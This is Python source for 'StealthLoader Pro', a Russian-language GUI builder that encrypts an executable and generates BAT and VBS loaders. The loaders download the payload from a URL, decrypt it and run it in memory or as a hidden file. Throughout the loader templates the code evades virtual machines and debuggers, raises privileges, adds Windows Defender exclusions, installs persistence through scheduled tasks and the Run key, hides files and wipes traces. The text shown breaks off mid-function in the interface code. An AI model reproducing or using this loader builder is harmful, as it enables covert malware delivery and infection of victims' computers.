#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
STEALTHLOADER PRO v3.0 - ADVANCED CUSTOMIZATION
Модульная система кастомизации лоадеров
"""

import base64
import os
import sys
import tkinter as tk
from tkinter import filedialog, messagebox, ttk, scrolledtext, Checkbutton, BooleanVar
import subprocess
import random
import string
import json
import hashlib
from datetime import datetime
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
from Crypto.Random import get_random_bytes

# ===== КОНСТАНТЫ =====
class Config:
    APP_NAME = "StealthLoader Pro"
    VERSION = "3.0.0"
    
    # Опции кастомизации
    OPTIONS = {
        'anti_vm': {'name': 'АНТИ-VM проверки', 'default': True, 'desc': 'Блокировка на виртуальных машинах'},
        'anti_debug': {'name': 'АНТИ-отладка', 'default': True, 'desc': 'Обнаружение отладчиков'},
        'uac_bypass': {'name': 'Обход UAC', 'default': True, 'desc': 'Автоматический запрос прав администратора'},
        'defender_exclude': {'name': 'Исключение в Defender', 'default': True, 'desc': 'Добавление папки в исключения'},
        'file_hide': {'name': 'Скрытие файлов', 'default': True, 'desc': 'Скрытие папок и EXE атрибутами'},
        'persistence': {'name': 'Автозагрузка', 'default': True, 'desc': 'Добавление в автозагрузку'},
        'memory_exec': {'name': 'In-Memory выполнение', 'default': True, 'desc': 'Запуск без записи на диск'},
        'delay_start': {'name': 'Случайная задержка', 'default': False, 'desc': 'Задержка перед запуском (2-10 сек)'},
        'decoy_process': {'name': 'Процесс-приманка', 'default': False, 'desc': 'Запуск легитимного процесса'},
        'network_check': {'name': 'Проверка сети', 'default': True, 'desc': 'Проверка интернет-соединения'},
        'signature_check': {'name': 'Проверка подписи', 'default': True, 'desc': 'Проверка целостности payload'},
        'cleanup': {'name': 'Очистка следов', 'default': True, 'desc': 'Удаление временных файлов'},
        'obfuscation': {'name': 'Обфускация', 'default': True, 'desc': 'Обфускация переменных и кода'},
    }
    
    # Стили
    COLORS = {
        'primary': '#2c3e50',
        'secondary': '#3498db',
        'success': '#27ae60',
        'danger': '#e74c3c',
        'warning': '#f39c12',
        'dark': '#34495e',
        'light': '#ecf0f1'
    }

config = Config()

# ===== УТИЛИТЫ =====
class Utilities:
    @staticmethod
    def generate_random_string(length=12):
        chars = string.ascii_letters + string.digits
        return ''.join(random.choices(chars, k=length))
    
    @staticmethod
    def get_file_hash(filepath):
        hasher = hashlib.sha256()
        with open(filepath, 'rb') as f:
            for chunk in iter(lambda: f.read(4096), b''):
                hasher.update(chunk)
        return hasher.hexdigest()

# ===== СИСТЕМА ШИФРОВАНИЯ =====
class EncryptionSystem:
    def __init__(self):
        self.key = get_random_bytes(32)
        self.iv = get_random_bytes(16)
    
    def encrypt_file(self, input_file):
        with open(input_file, 'rb') as f:
            plaintext = f.read()
        
        cipher = AES.new(self.key, AES.MODE_CBC, self.iv)
        padded_data = pad(plaintext, AES.block_size)
        ciphertext = cipher.encrypt(padded_data)
        
        file_hash = hashlib.sha256(plaintext).hexdigest()
        
        return {
            'metadata': {
                'original_name': os.path.basename(input_file),
                'original_size': len(plaintext),
                'hash': file_hash,
                'timestamp': datetime.now().isoformat()
            },
            'iv': base64.b64encode(self.iv).decode('utf-8'),
            'data': base64.b64encode(ciphertext).decode('utf-8'),
            'key': base64.b64encode(self.key).decode('utf-8')
        }

# ===== ГЕНЕРАТОР PAYLOAD =====
class PayloadGenerator:
    @staticmethod
    def create_payload(encrypted_package, output_file, format_type='txt'):
        if format_type == 'txt':
            return PayloadGenerator._create_txt_payload(encrypted_package, output_file)
        else:
            return PayloadGenerator._create_bin_payload(encrypted_package, output_file)
    
    @staticmethod
    def _create_txt_payload(encrypted_package, output_file):
        json_str = json.dumps(encrypted_package)
        
        # Обфускация
        garbage = [
            "# " + Utilities.generate_random_string(random.randint(20, 40)),
            "// " + Utilities.generate_random_string(random.randint(15, 35)),
            "REM " + Utilities.generate_random_string(random.randint(25, 45)),
            "; " + Utilities.generate_random_string(random.randint(18, 32)),
            "' " + Utilities.generate_random_string(random.randint(22, 38))
        ]
        
        lines = []
        lines.extend(garbage[:2])
        lines.append("--- BEGIN ENCRYPTED CONFIG ---")
        
        # Разбиваем JSON на части
        chunk_size = 70
        for i in range(0, len(json_str), chunk_size):
            chunk = json_str[i:i+chunk_size]
            lines.append(chunk)
            if i % 210 == 0 and i > 0:
                lines.append(random.choice(["#", "//"]) + " " + 
                           Utilities.generate_random_string(random.randint(15, 25)))
        
        lines.append("--- END ENCRYPTED CONFIG ---")
        lines.extend(garbage[2:])
        
        with open(output_file, 'w', encoding='utf-8') as f:
            f.write('\n'.join(lines))
        
        return output_file
    
    @staticmethod
    def _create_bin_payload(encrypted_package, output_file):
        with open(output_file, 'w', encoding='utf-8') as f:
            json.dump(encrypted_package, f, indent=2)
        return output_file

# ===== ГЕНЕРАТОР ЛОАДЕРОВ С КАСТОМИЗАЦИЕЙ =====
class AdvancedLoaderGenerator:
    @staticmethod
    def generate_bat_loader(payload_url, encryption_key, iv, options):
        """Генерация BAT лоадера с учетом выбранных опций"""
        
        loader_name = random.choice(["WinUpdate", "SystemService", "DriverHelper"])
        var_prefix = Utilities.generate_random_string(4).upper()
        work_dir = f"%ProgramData%\\{Utilities.generate_random_string(8)}"
        
        # Базовый шаблон
        template = f'''@echo off
setlocal EnableDelayedExpansion
chcp 65001 >nul
title {loader_name} Service

echo [{loader_name}] Initializing...
'''
        
        # === ОПЦИЯ: Случайная задержка ===
        if options.get('delay_start', False):
            template += f'''
REM === СЛУЧАЙНАЯ ЗАДЕРЖКА ===
set /a {var_prefix}_DELAY=%random% %% 9 + 2
echo [{loader_name}] Waiting for !{var_prefix}_DELAY! seconds...
timeout /t !{var_prefix}_DELAY! /nobreak >nul
'''
        
        # === ОПЦИЯ: Проверка сети ===
        if options.get('network_check', True):
            template += f'''
REM === ПРОВЕРКА СЕТИ ===
echo [{loader_name}] Checking network connection...
ping -n 1 8.8.8.8 >nul 2>&1
if %errorlevel% neq 0 (
    echo [{loader_name}] Error: No internet connection
    pause
    exit /b 1
)
'''
        
        # === ОПЦИЯ: Анти-отладка ===
        if options.get('anti_debug', True):
            template += f'''
REM === АНТИ-ОТЛАДКА ===
echo [{loader_name}] Checking for debuggers...
tasklist | findstr /i "ollydbg x64dbg ida windbg procmon" >nul 2>&1
if %errorlevel%==0 (
    echo [{loader_name}] Debugger detected
    exit /b
)
'''
        
        # === ОПЦИЯ: Анти-VM ===
        if options.get('anti_vm', True):
            template += f'''
REM === АНТИ-VM ПРОВЕРКИ ===
echo [{loader_name}] Checking virtualization...
wmic computersystem get model | findstr /i "virtual vmware vbox xen qemu" >nul 2>&1
if %errorlevel%==0 (
    echo [{loader_name}] Virtual environment detected
    exit /b
)

REM Дополнительные проверки VM
wmic bios get serialnumber | findstr /i "vmware virtual" >nul 2>&1
if %errorlevel%==0 exit /b
'''
        
        # === ОПЦИЯ: Проверка прав администратора ===
        if options.get('check_admin', True):
            template += f'''
REM === ПРОВЕРКА ПРАВ АДМИНИСТРАТОРА ===
echo [{loader_name}] Checking administrator privileges...
net session >nul 2>&1
if %errorlevel% neq 0 (
    echo [{loader_name}] Requesting elevation...
    
    REM === ОПЦИЯ: Обход UAC ===
    {'if 1==1 (' if options.get('uac_bypass', True) else 'REM UAC bypass disabled'}
    echo Set UAC = CreateObject^("Shell.Application"^) > "%temp%\\Elevate.vbs"
    echo UAC.ShellExecute "%~s0", "", "", "runas", 1 >> "%temp%\\Elevate.vbs"
    "%temp%\\Elevate.vbs"
    del "%temp%\\Elevate.vbs" >nul 2>&1
    {'exit /b' if options.get('uac_bypass', True) else 'REM exit /b'}
    {' ) else ( ' if options.get('uac_bypass', True) else ''}
    
    echo [{loader_name}] Administrator rights required
    pause
    exit /b 1
    {')' if options.get('uac_bypass', True) else ''}
)
'''
        
        # === Создание рабочей директории ===
        template += f'''
REM === СОЗДАНИЕ РАБОЧЕЙ ПАПКИ ===
set {var_prefix}_WORKDIR={work_dir}
echo [{loader_name}] Creating working directory...
if not exist "!{var_prefix}_WORKDIR!" mkdir "!{var_prefix}_WORKDIR!"
'''
        
        # === ОПЦИЯ: Исключение в Defender ===
        if options.get('defender_exclude', True):
            template += f'''
REM === ИСКЛЮЧЕНИЕ В DEFENDER ===
echo [{loader_name}] Configuring Windows Defender...
powershell -Command "try {{
    Add-MpPreference -ExclusionPath '!{var_prefix}_WORKDIR!' -ErrorAction Stop
    echo [{loader_name}] Defender exclusion added
}} catch {{
    echo [{loader_name}] Note: Defender configuration skipped
}}"
'''
        
        # === Скачивание payload ===
        template += f'''
REM === СКАЧИВАНИЕ PAYLOAD ===
echo [{loader_name}] Downloading payload...
set {var_prefix}_URL="{payload_url}"
set {var_prefix}_TEMP=%temp%\\{Utilities.generate_random_string(8)}.tmp

powershell -Command "[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; ^
    `$web = New-Object Net.WebClient; ^
    `$web.Headers.Add('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'); ^
    try {{ ^
        `$data = `$web.DownloadString('!{var_prefix}_URL!'); ^
        `$data | Out-File -Encoding UTF8 '!{var_prefix}_TEMP!'; ^
        echo [{loader_name}] Download successful
    }} catch {{ ^
        echo [{loader_name}] Download failed; ^
        exit 1 ^
    }}"
'''
        
        # === Извлечение данных ===
        template += f'''
REM === ИЗВЛЕЧЕНИЕ ДАННЫХ ===
echo [{loader_name}] Extracting payload data...
set {var_prefix}_ENCRYPTED=
for /f "usebackq tokens=*" %%a in ("!{var_prefix}_TEMP!") do (
    set "line=%%a"
    if not "!line!"=="" (
        if not "!line:~0,1!"=="#" if not "!line:~0,2!"=="//" if not "!line:~0,4!"=="REM " (
            echo !line! | findstr /r "^[A-Za-z0-9+/][A-Za-z0-9+/]*=*$" >nul
            if !errorlevel! equ 0 (
                if "!{var_prefix}_ENCRYPTED!"=="" set {var_prefix}_ENCRYPTED=!line!
            )
        )
    )
)
'''
        
        # === Дешифрование ===
        template += f'''
REM === ДЕШИФРОВАНИЕ PAYLOAD ===
if defined {var_prefix}_ENCRYPTED (
    echo [{loader_name}] Decrypting payload...
    
    powershell -Command "try {{
        `$encrypted = [Convert]::FromBase64String('!{var_prefix}_ENCRYPTED!');
        `$json = [Text.Encoding]::UTF8.GetString(`$encrypted) | ConvertFrom-Json;
        
        `$iv = [Convert]::FromBase64String(`$json.iv);
        `$data = [Convert]::FromBase64String(`$json.data);
        `$key = [Convert]::FromBase64String('{encryption_key}');
        
        `$aes = New-Object System.Security.Cryptography.AesManaged;
        `$aes.Mode = [System.Security.Cryptography.CipherMode]::CBC;
        `$aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7;
        `$aes.Key = `$key;
        `$aes.IV = `$iv;
        
        `$decryptor = `$aes.CreateDecryptor();
        `$decrypted = `$decryptor.TransformFinalBlock(`$data, 0, `$data.Length);
        
        # Проверка целостности
        {'`$hash = [System.Security.Cryptography.SHA256]::Create().ComputeHash(`$decrypted);' if options.get('signature_check', True) else 'REM Signature check disabled'}
        {'`$calcSig = [BitConverter]::ToString(`$hash).Replace(\'-\', \'\').ToLower();' if options.get('signature_check', True) else ''}
        {'if (`$calcSig -eq `$json.metadata.hash) {{' if options.get('signature_check', True) else 'if (1 -eq 1) {'}
        
        '''
        
        # === ОПЦИЯ: In-Memory выполнение или сохранение на диск ===
        if options.get('memory_exec', True):
            template += f'''
            # In-Memory выполнение
            `$assembly = [System.Reflection.Assembly]::Load(`$decrypted);
            `$assembly.EntryPoint.Invoke(`$null, `$null);
            echo [{loader_name}] Payload executed in memory
            '''
        else:
            template += f'''
            # Сохранение на диск
            `$exePath = '!{var_prefix}_WORKDIR!\\{loader_name}.exe';
            [System.IO.File]::WriteAllBytes(`$exePath, `$decrypted);
            
            '''
            # === ОПЦИЯ: Скрытие файлов ===
            if options.get('file_hide', True):
                template += f'''
            # Скрытие файла
            attrib +h +s `$exePath;
            '''
            
            template += f'''
            # Запуск
            Start-Process -FilePath `$exePath -WindowStyle Hidden;
            echo [{loader_name}] Payload saved and executed
            '''
        
        template += f'''
        {'}} else {{' if options.get('signature_check', True) else '}}
            echo [{loader_name}] Error: Integrity check failed
        {'}}' if options.get('signature_check', True) else '}
    }} catch {{
        echo [{loader_name}] Error: Decryption failed
        exit 1
    }}"
) else (
    echo [{loader_name}] Error: No encrypted data found
    exit 1
)
'''
        
        # === ОПЦИЯ: Процесс-приманка ===
        if options.get('decoy_process', False):
            template += f'''
REM === ПРОЦЕСС-ПРИМАНКА ===
echo [{loader_name}] Starting decoy process...
start /min notepad.exe
'''
        
        # === ОПЦИЯ: Автозагрузка ===
        if options.get('persistence', True):
            template += f'''
REM === НАСТРОЙКА АВТОЗАГРУЗКИ ===
echo [{loader_name}] Configuring persistence...

REM Метод 1: Планировщик задач
schtasks /create /tn "{loader_name}" ^
    /tr "'!{var_prefix}_WORKDIR!\\{loader_name}.exe'" ^
    /sc onlogon /ru System /f >nul 2>&1

if %errorlevel% neq 0 (
    REM Метод 2: Реестр
    reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" ^
        /v "{loader_name}" ^
        /t REG_SZ ^
        /d "'!{var_prefix}_WORKDIR!\\{loader_name}.exe'" ^
        /f >nul 2>&1
    
    if %errorlevel% equ 0 (
        echo [{loader_name}] Persistence configured (Registry)
    )
) else (
    echo [{loader_name}] Persistence configured (Task Scheduler)
)
'''
        
        # === ОПЦИЯ: Очистка следов ===
        if options.get('cleanup', True):
            template += f'''
REM === ОЧИСТКА СЛЕДОВ ===
echo [{loader_name}] Cleaning up...
if exist "!{var_prefix}_TEMP!" del "!{var_prefix}_TEMP!" >nul 2>&1

REM Очистка переменных
set {var_prefix}_URL=
set {var_prefix}_TEMP=
set {var_prefix}_ENCRYPTED=
set {var_prefix}_WORKDIR=
'''
        
        # === ОПЦИЯ: Скрытие BAT файла ===
        if options.get('file_hide', True):
            template += f'''
REM === СКРЫТИЕ СКРИПТА ===
attrib +h "%~f0" >nul 2>&1
'''
        
        # === Завершение ===
        template += f'''
echo ========================================
echo {loader_name} completed successfully
echo ========================================
{'timeout /t 5 /nobreak >nul' if not options.get('cleanup', True) else ''}
exit /b 0
'''
        
        return template
    
    @staticmethod
    def generate_vbs_loader(payload_url, encryption_key, iv, options):
        """Генерация VBS лоадера с учетом выбранных опций"""
        
        loader_name = random.choice(["SystemUpdate", "MaintenanceTool"])
        
        template = f'''Option Explicit
' {loader_name} - Advanced Custom Loader
' Generated with options: {json.dumps(options, indent=2)}

On Error Resume Next
'''
        
        # === ОПЦИЯ: Обфускация ===
        if options.get('obfuscation', True):
            template += '''
' === ОБФУСКАЦИЯ ПЕРЕМЕННЫХ ===
Dim {0}, {1}, {2}, {3}
{0} = "{4}"
{1} = "{5}"
{2} = "{6}"
{3} = "{7}"
'''.format(
                Utilities.generate_random_string(6),
                Utilities.generate_random_string(6),
                Utilities.generate_random_string(6),
                Utilities.generate_random_string(6),
                payload_url,
                encryption_key,
                iv,
                loader_name
            )
        else:
            template += f'''
Dim strURL, strKey, strIV, strLoaderName
strURL = "{payload_url}"
strKey = "{encryption_key}"
strIV = "{iv}"
strLoaderName = "{loader_name}"
'''
        
        # === Основные объекты ===
        template += '''
' === ИНИЦИАЛИЗАЦИЯ ОБЪЕКТОВ ===
Dim objShell, objFSO, objHTTP, objStream
Set objShell = CreateObject("WScript.Shell")
Set objFSO = CreateObject("Scripting.FileSystemObject")
Set objHTTP = CreateObject("MSXML2.XMLHTTP")
Set objStream = CreateObject("ADODB.Stream")
'''
        
        # === ОПЦИЯ: Проверка администратора ===
        if options.get('check_admin', True):
            template += '''
' === ПРОВЕРКА ПРАВ АДМИНИСТРАТОРА ===
Function IsAdmin()
    On Error Resume Next
    IsAdmin = False
    objShell.Run "net session", 0, True
    If Err.Number = 0 Then IsAdmin = True
    Err.Clear
End Function

If Not IsAdmin() Then
    '''
            
            if options.get('uac_bypass', True):
                template += '''
    ' === ОБХОД UAC ===
    Dim strVBS
    strVBS = "Set UAC = CreateObject(""Shell.Application"")" & vbCrLf & _
             "UAC.ShellExecute ""wscript.exe"", """"" & Chr(34) & WScript.ScriptFullName & Chr(34) & """", """", ""runas"", 1"
    
    Dim objTempFile
    Set objTempFile = objFSO.CreateTextFile(objShell.ExpandEnvironmentStrings("%TEMP%") & "\\elevate.vbs", True)
    objTempFile.Write strVBS
    objTempFile.Close
    
    objShell.Run "wscript.exe """ & objShell.ExpandEnvironmentStrings("%TEMP%") & "\\elevate.vbs""", 0, True
    objFSO.DeleteFile objShell.ExpandEnvironmentStrings("%TEMP%") & "\\elevate.vbs", True
    '''
            else:
                template += '''
    MsgBox "Administrator rights required!", vbExclamation, "Error"
    '''
            
            template += '''
    WScript.Quit
End If
'''
        
        # === ОПЦИЯ: Анти-VM ===
        if options.get('anti_vm', True):
            template += '''
' === АНТИ-VM ПРОВЕРКИ ===
Function IsVirtualMachine()
    On Error Resume Next
    IsVirtualMachine = False
    
    ' Проверка через WMI
    Dim objWMI, colItems, objItem
    Set objWMI = GetObject("winmgmts:\\.\root\cimv2")
    Set colItems = objWMI.ExecQuery("SELECT * FROM Win32_ComputerSystem", , 48)
    
    For Each objItem In colItems
        Dim strModel
        strModel = LCase(objItem.Model)
        If InStr(strModel, "virtual") > 0 Or _
           InStr(strModel, "vmware") > 0 Or _
           InStr(strModel, "virtualbox") > 0 Or _
           InStr(strModel, "vbox") > 0 Or _
           InStr(strModel, "qemu") > 0 Then
            IsVirtualMachine = True
            Exit For
        End If
    Next
    
    ' Проверка процессов VM
    Dim objProcess
    Set objProcess = objShell.Exec("tasklist")
    Dim strOutput
    strOutput = LCase(objProcess.StdOut.ReadAll)
    
    If InStr(strOutput, "vboxservice.exe") > 0 Or _
       InStr(strOutput, "vmwaretray.exe") > 0 Or _
       InStr(strOutput, "vmtoolsd.exe") > 0 Then
        IsVirtualMachine = True
    End If
    
    Set objWMI = Nothing
    Set colItems = Nothing
End Function

If IsVirtualMachine() Then
    WScript.Quit
End If
'''
        
        # === ОПЦИЯ: Проверка сети ===
        if options.get('network_check', True):
            template += '''
' === ПРОВЕРКА СЕТИ ===
Function CheckInternet()
    On Error Resume Next
    CheckInternet = False
    
    objHTTP.Open "GET", "http://www.google.com", False
    objHTTP.setRequestHeader "User-Agent", "Mozilla/5.0"
    objHTTP.Send
    
    If objHTTP.Status = 200 Then
        CheckInternet = True
    End If
    
    Err.Clear
End Function

If Not CheckInternet() Then
    MsgBox "Internet connection required!", vbExclamation, "Error"
    WScript.Quit
End If
'''
        
        # === Скачивание и обработка ===
        template += f'''
' === СКАЧИВАНИЕ PAYLOAD ===
Dim strTempFile, strContent, strEncrypted
strTempFile = objShell.ExpandEnvironmentStrings("%TEMP%") & "\\" & "{Utilities.generate_random_string(8)}.tmp"

objHTTP.Open "GET", strURL, False
objHTTP.setRequestHeader "User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
objHTTP.Send

If objHTTP.Status = 200 Then
    objStream.Open
    objStream.Type = 1
    objStream.Write objHTTP.responseBody
    objStream.SaveToFile strTempFile, 2
    objStream.Close
    
    ' Чтение файла
    Dim objFile
    Set objFile = objFSO.OpenTextFile(strTempFile, 1, False, -1)
    strContent = objFile.ReadAll
    objFile.Close
    '''
        
        # === Извлечение данных ===
        template += '''
    ' Извлечение зашифрованных данных
    Dim arrLines, i, strLine
    arrLines = Split(strContent, vbNewLine)
    
    For i = 0 To UBound(arrLines)
        strLine = Trim(arrLines(i))
        If strLine <> "" Then
            If Left(strLine, 1) <> "#" And _
               Left(strLine, 2) <> "//" And _
               Left(strLine, 4) <> "REM " And _
               Left(strLine, 1) <> ";" Then
               
                ' Проверка на Base64
                If IsBase64(strLine) Then
                    strEncrypted = strLine
                    Exit For
                End If
            End If
        End If
    Next
    '''
        
        # === Дешифрование и выполнение ===
        template += f'''
    If strEncrypted <> "" Then
        ' PowerShell команда для дешифрования
        Dim strPSCommand
        strPSCommand = "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -Command ""& {{" & _
            "$enc = [Convert]::FromBase64String('" & strEncrypted & "'); " & _
            "$json = [Text.Encoding]::UTF8.GetString($enc) | ConvertFrom-Json; " & _
            "$iv = [Convert]::FromBase64String($json.iv); " & _
            "$data = [Convert]::FromBase64String($json.data); " & _
            "$key = [Convert]::FromBase64String('" & strKey & "'); " & _
            "$aes = New-Object System.Security.Cryptography.AesManaged; " & _
            "$aes.Mode = 'CBC'; $aes.Padding = 'PKCS7'; " & _
            "$aes.Key = $key; $aes.IV = $iv; " & _
            "$dec = $aes.CreateDecryptor(); " & _
            "$decrypted = $dec.TransformFinalBlock($data, 0, $data.Length); "
        
        '''
        
        # === ОПЦИЯ: In-Memory выполнение ===
        if options.get('memory_exec', True):
            template += '''
            ' In-Memory выполнение
            strPSCommand = strPSCommand & _
                "[Reflection.Assembly]::Load($decrypted).EntryPoint.Invoke($null, $null); "
            '''
        else:
            template += f'''
            ' Сохранение на диск
            Dim strExePath
            strExePath = objShell.ExpandEnvironmentStrings("%ProgramData%") & "\\{Utilities.generate_random_string(8)}.exe"
            strPSCommand = strPSCommand & _
                "[System.IO.File]::WriteAllBytes('" & strExePath & "', $decrypted); "
            '''
            
            # === ОПЦИЯ: Скрытие файлов ===
            if options.get('file_hide', True):
                template += '''
                ' Скрытие файла
                strPSCommand = strPSCommand & _
                    "attrib +h +s '" & strExePath & "'; "
                '''
            
            template += '''
            ' Запуск
            strPSCommand = strPSCommand & _
                "Start-Process -FilePath '" & strExePath & "' -WindowStyle Hidden; "
            '''
        
        template += '''
        strPSCommand = strPSCommand & "}}"""
        
        ' Выполнение PowerShell
        objShell.Run strPSCommand, 0, True
        '''
        
        # === ОПЦИЯ: Автозагрузка ===
        if options.get('persistence', True) and not options.get('memory_exec', True):
            template += f'''
        ' === АВТОЗАГРУЗКА ===
        On Error Resume Next
        objShell.RegWrite "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\" & strLoaderName, _
            Chr(34) & strExePath & Chr(34), "REG_SZ"
        Err.Clear
        '''
        
        # === ОПЦИЯ: Исключение в Defender ===
        if options.get('defender_exclude', True) and not options.get('memory_exec', True):
            template += f'''
        ' === ИСКЛЮЧЕНИЕ В DEFENDER ===
        Dim strPSDefender
        strPSDefender = "powershell -Command ""Add-MpPreference -ExclusionPath '" & _
            Left(strExePath, InStrRev(strExePath, "\\") - 1) & "'"""
        objShell.Run strPSDefender, 0, True
        '''
        
        template += '''
    End If
    
    '''
        
        # === ОПЦИЯ: Очистка следов ===
        if options.get('cleanup', True):
            template += '''
    ' Очистка временного файла
    On Error Resume Next
    objFSO.DeleteFile strTempFile, True
    Err.Clear
    '''
        
        template += '''
End If

'''
        
        # === Вспомогательные функции ===
        template += '''
' === ВСПОМОГАТЕЛЬНЫЕ ФУНКЦИИ ===
Function IsBase64(str)
    On Error Resume Next
    Dim regex
    Set regex = New RegExp
    regex.Pattern = "^[A-Za-z0-9+/]*={0,2}$"
    regex.IgnoreCase = True
    IsBase64 = regex.Test(str) And Len(str) > 100
    Set regex = Nothing
End Function

'''
        
        # === Очистка объектов ===
        template += '''
' === ОЧИСТКА ОБЪЕКТОВ ===
Set objShell = Nothing
Set objFSO = Nothing
Set objHTTP = Nothing
Set objStream = Nothing

WScript.Quit
'''
        
        return template

# ===== ГРАФИЧЕСКИЙ ИНТЕРФЕЙС С КАСТОМИЗАЦИЕЙ =====
class AdvancedStealthLoaderGUI:
    def __init__(self, root):
        self.root = root
        self.setup_window()
        self.setup_styles()
        self.create_widgets()
        self.encryption = None
        self.current_payload = None
        self.options_vars = {}
        
    def setup_window(self):
        self.root.title(f"{config.APP_NAME} v{config.VERSION}")
        self.root.geometry("1000x800")
        self.root.minsize(900, 700)
        
        # Центрирование
        self.root.update_idletasks()
        width = self.root.winfo_width()
        height = self.root.winfo_height()
        x = (self.root.winfo_screenwidth() // 2) - (width // 2)
        y = (self.root.winfo_screenheight() // 2) - (height // 2)
        self.root.geometry(f'{width}x{height}+{x}+{y}')
        
    def setup_styles(self):
        style = ttk.Style()
        style.theme_use('clam')
        
        # Настройка стилей
        style.configure('Title.TLabel', 
                       font=('Segoe UI', 16, 'bold'),
                       foreground=config.COLORS['primary'])
        
        style.configure('Option.TCheckbutton',
                       font=('Segoe UI', 9))
        
        style.configure('Accent.TButton',
                       font=('Segoe UI', 10, 'bold'),
                       foreground='white',
                       background=config.COLORS['secondary'])
        
    def create_widgets(self):
        # Главный контейнер
        main_container = ttk.Frame(self.root, padding="10")
        main_container.pack(fill='both', expand=True)
        
        # Заголовок
        title_frame = ttk.Frame(main_container)
        title_frame.pack(fill='x', pady=(0, 10))
        
        ttk.Label(title_frame, 
                 text=config.APP_NAME,
                 style='Title.TLabel').pack(side='left')
        
        ttk.Label(title_frame,
                 text=f"v{config.VERSION}",
                 font=('Segoe UI', 9)).pack(side='right')
        
        # Панель вкладок
        notebook = ttk.Notebook(main_container)
        notebook.pack(fill='both', expand=True)
        
        # Вкладки
        self.create_payload_tab(notebook)
        self.create_loader_tab(notebook)
        self.create_settings_tab(notebook)
        
        # Статус бар
        self.status_var = tk.StringVar(value="Готов")
        status_bar = ttk.Label(main_container, 
                              textvariable=self.status_var,
                              relief='sunken',
                              padding=(5, 2))
        status_bar.pack(side='bottom', fill='x', pady=(10, 0))
        
    def create_payload_tab(self, notebook):
        tab = ttk.Frame(notebook, padding="15")
        notebook.add(tab, text="Создать Payload")
        
        container = ttk.Frame(tab)
        container.pack(fill='both', expand=True)
        
        # Левая панель - выбор файла
        left_panel = ttk.LabelFrame(container, text="Выбор файла", padding="10")
        left_panel.pack(side='left', fill='both', expand=True, padx=(0, 5))
        
        self.file_path = tk.StringVar()
        
        file_frame = ttk.Frame(left_panel)
        file_frame.pack(fill='x', pady=5)
        
        ttk.Label(file_frame, text="EXE файл:").pack(side='left', padx=(0, 10))
        
        self.file_entry = ttk.Entry(file_frame, textvariable=self.file_path, width=40)
        self.file_entry.pack(side='left', fill='x', expand=True, padx=(0, 10))
        
        ttk.Button(file_frame, text="Обзор...", command=self.browse_file).pack(side='right')
        
        # Формат payload
        format_frame = ttk.LabelFrame(left_panel, text="Формат payload", padding="10")
        format_frame.pack(fill='x', pady=10)
        
        self.payload_format = tk.StringVar(value='txt')
        
        ttk.Radiobutton(format_frame, 
                       text=".TXT (рекомендуется для FUD)",
                       variable=self.payload_format,
                       value='txt').pack(anchor='w', pady=2)
        
        ttk.Radiobutton(format_frame,
                       text=".BIN (структурированный JSON)",
                       variable=self.payload_format,
                       value='bin').pack(anchor='w', pady=2)
        
        # Кнопка создания
        ttk.Button(left_panel,
                  text="Создать Payload",
                  style='Accent.TButton',
                  command=self.create_payload).pack(pady=20)
        
        # Правая панель - результат
        right_panel = ttk.LabelFrame(container, text="Результат", padding="10")
        right_panel.pack(side='right', fill='both', expand=True, padx=(5, 0))
        
        self.result_text = scrolledtext.ScrolledText(right_panel, height=20)
        self.result_text.pack(fill='both', expand=True)
        
    def create_loader_tab(self, notebook):
        tab = ttk.Frame(notebook, padding="10")
        notebook.add(tab, text="Создать лоадер")
        
        # Контейнер с прокруткой
        canvas = tk.Canvas(tab)
        scrollbar = ttk.Scrollbar(tab, orient="vertical", command=canvas.yview)
        scrollable_frame = ttk.Frame(canvas)
        
        scrollable_frame.bind(
            "<Configure>",
            lambda e: canvas.configure(scrollregion=canvas.bbox("all"))
        )
        
        canvas.create_window((0, 0), window=scrollable_frame, anchor="nw")
        canvas.configure(yscrollcommand=scrollbar.set)
        
        canvas.pack(side="left", fill="both", expand=True)
        scrollbar.pack(side="right", fill="y")
        
        # Основной контент
        container = ttk.Frame(scrollable_frame, padding="10")
        container.pack(fill='both', expand=True)
        
        # Секция 1: Основные параметры
        basic_frame = ttk.LabelFrame(container, text="Основные параметры", padding="15")
        basic_frame.pack(fill='x', pady=(0, 15))
        
        # URL
        url_row = ttk.Frame(basic_frame)
        url_row.pack(fill='x', pady=5)
        
        ttk.Label(url_row, text="URL payload:", width=15).pack(side='left')
        self.url_entry = ttk.Entry(url_row)
        self.url_entry.pack(side='left', fill='x', expand=True, padx=(0, 10))
        
        ttk.Button(url_row, text="Тест", command=self.test_url).pack(side='right')
        
        # Ключ
        key_row = ttk.Frame(basic_frame)
        key_row.pack(fill='x', pady=5)
        
        ttk.Label(key_row, text="Ключ:", width=15).pack(side='left')
        self.key_entry = ttk.Entry(key_row, show="*", width=50)
        self.key_entry.pack(side='left', fill='x', expand=True, padx=(0, 10))
        
        ttk.Button(key_row, text="Показать", 
                  command=lambda: self.toggle_password(self.key_entry)).pack(side='right')
        
        # IV
        iv_row = ttk.Frame(basic_frame)
        iv_row.pack(fill='x', pady=5)
        
        ttk.Label(iv_row, text="IV:", width=15).pack(side='left')
        self.iv_entry = ttk.Entry(iv_row, show="*", width=50)
        self.iv_entry.pack(side='left', fill='x', expand=True, padx=(0, 10))
        
        ttk.Button(iv_row, text="Показать",
                  command=lambda: self.toggle_password(self.iv_entry)).pack(side='right')
        
        # Тип лоадера
        type_row = ttk.Frame(basic_frame)
        type_row.pack(fill='x', pady=10)
        
        ttk.Label(type_row, text="Тип лоадера:", width=15).pack(side='left')
        
        self.loader_type = tk.StringVar(value="bat")
        
        ttk.Radiobutton(type_row,
                       text="BAT файл",
                       variable=self.loader_type,
                       value="bat").pack(side='left', padx=10)
        
        ttk.Radiobutton(type_row,
                       text="VBS файл",
                       variable=self.loader_type,
                       value="vbs").pack(side='left')
        
        # Секция 2: Опции кастомизации
        options_frame = ttk.LabelFrame(container, text="Опции кастомизации", padding="15")
        options_frame.pack(fill='x', pady=(0, 15))
        
        # Создаем чекбоксы для всех опций
